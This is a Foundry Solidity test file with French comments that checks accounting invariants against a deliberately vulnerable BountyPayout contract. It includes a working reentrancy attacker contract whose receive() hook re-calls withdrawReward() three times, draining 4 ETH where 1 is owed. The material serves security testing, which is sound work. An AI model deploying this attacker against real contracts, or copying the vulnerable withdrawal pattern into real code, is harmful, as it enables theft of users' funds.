// SPDX-License-Identifier: MIT
pragma solidity ^0.8.20;

import "forge-std/Test.sol";
import {BountyPayout} from "../../src/vulnerable/BountyPayout.sol";

contract VulnReentrantHunter {
    BountyPayout public immutable payout;
    uint256 public depth;

    constructor(BountyPayout _payout) {
        payout = _payout;
    }

    function attack() external {
        depth = 0;
        payout.withdrawReward();
    }

    receive() external payable {
        if (depth < 3) {
            depth++;
            try payout.withdrawReward() {} catch {}
        }
    }
}

// Meme comptabilite que les invariants : sur le contrat VULNERABLE, elle doit etre violee
contract PayoutInvariantVulnerableTest is Test {
    BountyPayout payout;
    VulnReentrantHunter attacker;
    address honest = address(0x1000);

    function setUp() public {
        payout = new BountyPayout();
        attacker = new VulnReentrantHunter(payout);
    }

    function test_invariantsAreViolatedOnVulnerableContract() public {
        vm.deal(address(this), 10 ether);
        payout.depositReward{value: 5 ether}(honest);
        payout.depositReward{value: 1 ether}(address(attacker));

        uint256 deposited = 6 ether;
        uint256 withdrawn = 1 ether; // comptabilite "fantome" : seul le du legitime est compte

        attacker.attack();

        // Invariant 1 (solde = depose - retire) : FAUX sur le contrat vulnerable
        assertTrue(address(payout).balance != deposited - withdrawn);

        // Invariant 2 (solde = somme des dus) : FAUX sur le contrat vulnerable
        uint256 owed = payout.rewards(honest) + payout.rewards(address(attacker));
        assertTrue(address(payout).balance != owed);

        // L'attaquant avait droit a 1 ETH, il en a recu 4 (1 + 3 rappels)
        assertEq(address(attacker).balance, 4 ether);
    }
}

